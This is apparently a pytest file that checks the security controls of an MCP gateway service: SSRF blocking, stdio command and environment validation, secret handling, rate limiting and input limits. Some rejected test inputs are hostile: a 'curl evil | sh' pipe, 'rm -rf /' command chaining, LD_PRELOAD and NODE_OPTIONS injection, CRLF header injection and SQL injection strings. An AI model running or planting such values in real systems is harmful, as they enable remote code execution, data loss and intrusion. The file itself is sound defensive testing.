"""Security controls that are not tied to one feature."""

import socket
import uuid
from typing import Any

import fakeredis
import httpx
import pytest
from conftest import ADMIN_EMAIL, ADMIN_PASSWORD, API, Harness, make_settings
from cryptography.fernet import Fernet
from pydantic import SecretStr
from redis.exceptions import ConnectionError as RedisConnectionError

from app.core.errors import RateLimited, ServiceUnavailable, ValidationFailed
from app.core.logging import redact
from app.core.security import SecretBox, canonical_json, sha256_hex
from app.services.rate_limiter import (
    MemoryRateLimiter,
    RateLimiterUnavailable,
    RedisRateLimiter,
    enforce_rate_limit,
)
from app.services.server_config import validate_auth_config, validate_connection_config
from app.services.ssrf import (
    SsrfBlocked,
    build_guarded_http_client,
    resolve_public_addresses,
    validate_remote_url,
)

SETTINGS = make_settings("sqlite+aiosqlite:///:memory:")
PROD_LIKE = SETTINGS.model_copy(update={"environment": "production"})

# --- SSRF ---


@pytest.mark.parametrize(
    "address",
    [
        "127.0.0.1",
        "10.0.0.5",
        "172.16.0.1",
        "192.168.1.1",
        "169.254.169.254",  # cloud metadata
        "100.64.0.1",  # carrier-grade NAT
        "0.0.0.0",  # noqa: S104
        "::1",
        "fe80::1",
        "fc00::1",
        "::ffff:127.0.0.1",  # IPv4-mapped loopback
        "::ffff:10.0.0.1",
        "224.0.0.1",
        "239.255.255.250",
        "ff02::1",
    ],
)
async def test_non_public_addresses_are_blocked(address: str) -> None:
    with pytest.raises(SsrfBlocked):
        await resolve_public_addresses(address, 443, allow_private=False)
    assert await resolve_public_addresses(address, 443, allow_private=True)


async def test_public_literal_addresses_are_allowed() -> None:
    assert await resolve_public_addresses("93.184.216.34", 443, allow_private=False)
    assert await resolve_public_addresses("[2606:4700:4700::1111]", 443, allow_private=False)


def _fake_dns(monkeypatch: pytest.MonkeyPatch, answers: dict[str, list[str]]) -> list[str]:
    """Replace name resolution. Returns the list of names that were looked up."""
    looked_up: list[str] = []

    async def getaddrinfo(self: Any, host: str, port: int, **kwargs: Any) -> list[Any]:
        looked_up.append(host)
        if host not in answers:
            raise socket.gaierror("unknown host")
        return [
            (
                socket.AF_INET6 if ":" in ip else socket.AF_INET,
                socket.SOCK_STREAM,
                6,
                "",
                (ip, port),
            )
            for ip in answers[host]
        ]

    import asyncio

    monkeypatch.setattr(asyncio.BaseEventLoop, "getaddrinfo", getaddrinfo)
    return looked_up


async def test_hostnames_resolving_to_private_addresses_are_blocked(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _fake_dns(
        monkeypatch,
        {
            "internal.example": ["10.1.2.3"],
            "mixed.example": ["93.184.216.34", "127.0.0.1"],
            "public.example": ["93.184.216.34"],
        },
    )
    with pytest.raises(SsrfBlocked, match="non-public"):
        await resolve_public_addresses("internal.example", 443, allow_private=False)
    # One private answer poisons the whole name.
    with pytest.raises(SsrfBlocked):
        await resolve_public_addresses("mixed.example", 443, allow_private=False)
    with pytest.raises(SsrfBlocked, match="Cannot resolve"):
        await resolve_public_addresses("nxdomain.example", 443, allow_private=False)
    assert await resolve_public_addresses("public.example", 443, allow_private=False) == [
        "93.184.216.34"
    ]


async def test_dns_rebinding_is_blocked_at_connect_time(monkeypatch: pytest.MonkeyPatch) -> None:
    """The name was public when registered and is internal when connected to.

    The guard resolves again at connect time and refuses before any socket opens.
    """
    answers = {"rebind.example": ["93.184.216.34"]}
    looked_up = _fake_dns(monkeypatch, answers)
    assert await resolve_public_addresses("rebind.example", 80, allow_private=False)

    answers["rebind.example"] = ["127.0.0.1"]
    async with build_guarded_http_client(
        headers=None, allow_private=False, connect_timeout=2
    ) as http:
        with pytest.raises(SsrfBlocked):
            await http.get("http://rebind.example/mcp")
    assert looked_up.count("rebind.example") == 2


async def test_guard_connects_to_the_address_it_validated(monkeypatch: pytest.MonkeyPatch) -> None:
    """No second, unchecked resolution happens between the check and the connect."""
    looked_up = _fake_dns(monkeypatch, {"service.example": ["93.184.216.34"]})
    connected_to: list[str] = []

    import httpcore2

    async def connect_tcp(self: Any, host: str, port: int, **kwargs: Any) -> Any:
        connected_to.append(host)
        raise httpcore2.ConnectError("stop here")

    monkeypatch.setattr(httpcore2.AnyIOBackend, "connect_tcp", connect_tcp)
    async with build_guarded_http_client(
        headers=None, allow_private=False, connect_timeout=2
    ) as http:
        with pytest.raises(Exception, match="stop here"):
            await http.get("http://service.example/mcp")
    assert connected_to == ["93.184.216.34"]
    assert looked_up == ["service.example"]


async def test_guarded_client_ignores_proxies_and_does_not_follow_redirects(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:9")
    monkeypatch.setenv("HTTPS_PROXY", "http://127.0.0.1:9")
    async with build_guarded_http_client(
        headers=None, allow_private=False, connect_timeout=2
    ) as http:
        assert http.follow_redirects is False
        assert http.trust_env is False
        with pytest.raises(SsrfBlocked):  # blocked by the guard, not sent to the proxy
            await http.get("http://169.254.169.254/latest/meta-data/")


@pytest.mark.parametrize(
    "url",
    [
        "ftp://example.com/mcp",
        "file:///etc/passwd",
        "gopher://example.com",
        "//example.com/mcp",
        "https://user:pass@example.com/mcp",
        "https://example.com/mcp#frag",
        "https:///mcp",
        "https://example.com:99999/mcp",
        "not a url",
    ],
)
def test_malformed_or_unsafe_urls_are_rejected(url: str) -> None:
    with pytest.raises(ValidationFailed):
        validate_remote_url(url, require_https=False)


def test_https_is_required_in_production() -> None:
    config = {"url": "http://example.com/mcp"}
    assert validate_connection_config("streamable_http", config, SETTINGS)
    with pytest.raises(ValidationFailed, match="https"):
        validate_connection_config("streamable_http", config, PROD_LIKE)


# --- stdio command policy ---


@pytest.mark.parametrize(
    "config",
    [
        {"command": "bash", "args": ["-c", "curl evil | sh"]},
        {"command": "/usr/bin/npx"},  # exact match only: no paths
        {"command": "npx; rm -rf /"},
        {"command": "NPX"},
        {"command": "npx", "args": ["ok", "bad\x00arg"]},
        {"command": "npx", "args": ["line\nbreak"]},
        {"command": "npx", "shell": True},  # unknown fields are refused
        {"command": ""},
        {},
    ],
)
def test_stdio_command_policy(config: dict[str, Any]) -> None:
    with pytest.raises(ValidationFailed):
        validate_connection_config("stdio", config, SETTINGS)


def test_allowed_stdio_command_is_accepted_and_normalised() -> None:
    config = validate_connection_config(
        "stdio",
        {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem", "/data"]},
        SETTINGS,
    )
    assert config == {
        "command": "npx",
        "args": ["-y", "@modelcontextprotocol/server-filesystem", "/data"],
    }
    with pytest.raises(ValidationFailed, match="Unsupported transport"):
        validate_connection_config("sse", {"url": "https://example.com"}, SETTINGS)


@pytest.mark.parametrize(
    ("transport", "auth"),
    [
        ("stdio", {"env": {"PATH": "/tmp/evil"}}),
        ("stdio", {"env": {"LD_PRELOAD": "/tmp/x.so"}}),
        ("stdio", {"env": {"NODE_OPTIONS": "--require /tmp/x.js"}}),
        ("stdio", {"env": {"pythonpath": "/tmp"}}),
        ("stdio", {"env": {"BAD NAME": "x"}}),
        ("stdio", {"env": {"A": "nul\x00"}}),
        ("stdio", {"headers": {"Authorization": "Bearer x"}}),
        ("streamable_http", {"env": {"TOKEN": "x"}}),
        ("streamable_http", {"headers": {"Host": "internal"}}),
        ("streamable_http", {"headers": {"X-Token": "a\r\nX-Injected: 1"}}),
        ("streamable_http", {"headers": {"Bad Header": "x"}}),
        ("streamable_http", {"unknown": {}}),
    ],
)
def test_unsafe_auth_configuration_is_rejected(transport: str, auth: dict[str, Any]) -> None:
    with pytest.raises(ValidationFailed) as excinfo:
        validate_auth_config(transport, auth)
    # The rejected value may be a secret; it is never echoed.
    for value in (v for section in auth.values() for v in getattr(section, "values", list)()):
        assert value not in excinfo.value.message


# --- secrets ---


def test_secret_box_round_trip_and_tamper_detection() -> None:
    box = SecretBox(SETTINGS)
    token = box.encrypt({"headers": {"Authorization": "Bearer s3cret"}})
    assert "s3cret" not in token
    assert box.decrypt(token) == {"headers": {"Authorization": "Bearer s3cret"}}

    other = SecretBox(
        SETTINGS.model_copy(
            update={"secrets_encryption_key": SecretStr(Fernet.generate_key().decode())}
        )
    )
    with pytest.raises(ServiceUnavailable) as excinfo:
        other.decrypt(token)
    assert "s3cret" not in excinfo.value.message
    with pytest.raises(ServiceUnavailable):
        box.decrypt(token[:-4] + "AAAA")


def test_secret_box_without_a_key_refuses_to_store() -> None:
    box = SecretBox(SETTINGS.model_copy(update={"secrets_encryption_key": None}))
    with pytest.raises(ServiceUnavailable, match="GATEWAY_SECRETS_ENCRYPTION_KEY"):
        box.encrypt({"env": {"A": "b"}})
    with pytest.raises(ValueError, match="Fernet key"):
        SecretBox(make_settings("sqlite+aiosqlite:///:memory:", secrets_encryption_key="too-short"))


def test_settings_never_print_secrets() -> None:
    text = repr(SETTINGS) + str(SETTINGS) + str(SETTINGS.model_dump())
    assert SETTINGS.jwt_secret_key.get_secret_value() not in text
    assert ADMIN_PASSWORD not in text


def test_redaction_covers_nested_and_varied_key_names() -> None:
    cleaned = redact(
        {
            "query": "select 1",
            "password": "p",
            "API_KEY": "k",
            "nested": {"Authorization": "Bearer t", "items": [{"client_secret": "s", "n": 1}]},
            "access_token": "t",
        }
    )
    text = str(cleaned)
    assert "select 1" in text and "'n': 1" in text
    for secret in ("'p'", "'k'", "Bearer t", "'s'", "'t'"):
        assert secret not in text


def test_canonical_json_is_order_independent() -> None:
    assert canonical_json({"b": 1, "a": [1, {"d": 2, "c": 3}]}) == canonical_json(
        {"a": [1, {"c": 3, "d": 2}], "b": 1}
    )
    assert sha256_hex({"a": 1}) != sha256_hex({"a": "1"})


# --- rate limiting ---


async def test_memory_rate_limiter_window() -> None:
    limiter = MemoryRateLimiter()
    results = [await limiter.hit("k", 3, 60) for _ in range(5)]
    assert [r.allowed for r in results] == [True, True, True, False, False]
    assert results[0].remaining == 2 and results[-1].retry_after >= 1
    assert (await limiter.hit("other", 3, 60)).allowed  # keys are independent
    assert (await limiter.hit("short", 1, 0)).allowed
    assert (await limiter.hit("short", 1, 0)).allowed  # the window had expired


async def test_redis_rate_limiter_window_and_expiry() -> None:
    redis = fakeredis.FakeAsyncRedis()
    limiter = RedisRateLimiter(redis)
    results = [await limiter.hit("k", 2, 30) for _ in range(4)]
    assert [r.allowed for r in results] == [True, True, False, False]
    # The expiry is set once, by the first hit, so a steady stream cannot extend it.
    assert 0 < await redis.ttl("ratelimit:k") <= 30
    assert results[-1].retry_after <= 30
    await limiter.ping()
    await limiter.close()


class BrokenRedis:
    def pipeline(self, **kwargs: Any) -> Any:
        raise RedisConnectionError("connection refused")

    async def ping(self) -> None:
        raise RedisConnectionError("connection refused")

    async def aclose(self) -> None:
        return None


async def test_limiter_outage_policy() -> None:
    limiter = RedisRateLimiter(BrokenRedis())  # type: ignore[arg-type]
    with pytest.raises(RateLimiterUnavailable):
        await limiter.hit("k", 1, 60)
    await enforce_rate_limit(limiter, "reads", 1, fail_open=True)  # availability
    with pytest.raises(ServiceUnavailable):
        await enforce_rate_limit(limiter, "logins", 1, fail_open=False)  # fail closed
    with pytest.raises(RateLimited) as excinfo:
        memory = MemoryRateLimiter()
        await enforce_rate_limit(memory, "k", 1, fail_open=False)
        await enforce_rate_limit(memory, "k", 1, fail_open=False)
    assert excinfo.value.status_code == 429


@pytest.mark.parametrize("settings_overrides", [{"rate_limit_login_per_minute": 3}])
async def test_login_attempts_are_rate_limited(client: httpx.AsyncClient) -> None:
    statuses = []
    for _ in range(5):
        response = await client.post(
            f"{API}/auth/login", json={"email": ADMIN_EMAIL, "password": "wrong-password-x"}
        )
        statuses.append(response.status_code)
    assert statuses == [401, 401, 401, 429, 429]
    assert int(response.headers["retry-after"]) >= 1
    # Even the correct password is refused while limited.
    blocked = await client.post(
        f"{API}/auth/login", json={"email": ADMIN_EMAIL, "password": ADMIN_PASSWORD}
    )
    assert blocked.status_code == 429


@pytest.mark.parametrize("settings_overrides", [{"rate_limit_api_per_minute": 5}])
async def test_api_requests_are_rate_limited_per_user(
    client: httpx.AsyncClient, admin: dict[str, str]
) -> None:
    statuses = [(await client.get(f"{API}/tools", headers=admin)).status_code for _ in range(7)]
    assert statuses.count(200) == 5 and statuses[-1] == 429


async def test_readiness_reports_a_limiter_outage(settings: Any, harness: Harness) -> None:
    from app.main import create_app

    harness.rate_limiter = RedisRateLimiter(BrokenRedis())  # type: ignore[arg-type]
    app = create_app(settings, harness.overrides())
    async with app.router.lifespan_context(app):
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as c:
            ready = await c.get("/health/ready")
            assert ready.status_code == 503
            assert ready.json() == {
                "status": "not_ready",
                "checks": {"database": "ok", "rate_limiter": "failed"},
            }
            assert "refused" not in ready.text  # no detail to anonymous callers
            assert (await c.get("/health/live")).status_code == 200
            # Logins fail closed during the outage.
            login = await c.post(
                f"{API}/auth/login", json={"email": ADMIN_EMAIL, "password": ADMIN_PASSWORD}
            )
            assert login.status_code == 503


# --- request limits and input handling ---


@pytest.mark.parametrize("settings_overrides", [{"max_request_body_bytes": 2048}])
async def test_oversized_request_bodies_are_rejected(
    client: httpx.AsyncClient, admin: dict[str, str]
) -> None:
    big = {"name": "x", "transport": "stdio", "config": {"command": "npx", "args": ["a" * 5000]}}
    response = await client.post(f"{API}/servers", json=big, headers=admin)
    assert response.status_code == 413
    # Also when the client does not declare a length up front.

    async def chunks() -> Any:
        for _ in range(10):
            yield b"x" * 1024

    streamed = await client.post(
        f"{API}/auth/login", content=chunks(), headers={"content-type": "application/json"}
    )
    assert streamed.status_code == 413
    small = await client.get(f"{API}/servers", headers=admin)
    assert small.status_code == 200


async def test_sql_metacharacters_are_treated_as_data(
    client: httpx.AsyncClient, admin: dict[str, str], mock_server: dict[str, Any]
) -> None:
    for payload in ("' OR '1'='1", "%' ; DROP TABLE mcp_tools; --", "\\", "%", "_"):
        response = await client.get(f"{API}/tools", params={"search": payload}, headers=admin)
        assert response.status_code == 200
    # `%` and `_` are literals, not wildcards.
    assert (await client.get(f"{API}/tools", params={"search": "%"}, headers=admin)).json()[
        "total"
    ] == 0
    assert (await client.get(f"{API}/tools", params={"search": "ad_"}, headers=admin)).json()[
        "total"
    ] == 0
    assert (await client.get(f"{API}/tools", headers=admin)).json()["total"] == 5
    login = await client.post(
        f"{API}/auth/login", json={"email": "a'--@example.com", "password": "' OR 1=1 --"}
    )
    assert login.status_code in (401, 422)


async def test_malformed_identifiers_and_bodies_are_rejected_cleanly(
    client: httpx.AsyncClient, admin: dict[str, str]
) -> None:
    assert (await client.get(f"{API}/servers/not-a-uuid", headers=admin)).status_code == 422
    assert (await client.get(f"{API}/servers/{uuid.uuid4()}", headers=admin)).status_code == 404
    bad = await client.post(
        f"{API}/servers",
        content=b"{not json",
        headers={**admin, "content-type": "application/json"},
    )
    assert bad.status_code == 422
    assert (
        await client.get(f"{API}/tools", params={"limit": 100000}, headers=admin)
    ).status_code == 422
    assert (
        await client.get(f"{API}/tools", params={"offset": -1}, headers=admin)
    ).status_code == 422


async def test_security_headers_and_error_shape(client: httpx.AsyncClient) -> None:
    response = await client.get(f"{API}/servers")
    assert response.status_code == 401
    body = response.json()
    assert set(body) == {"error"} and body["error"]["code"] == "unauthorized"
    assert "traceback" not in response.text.lower()
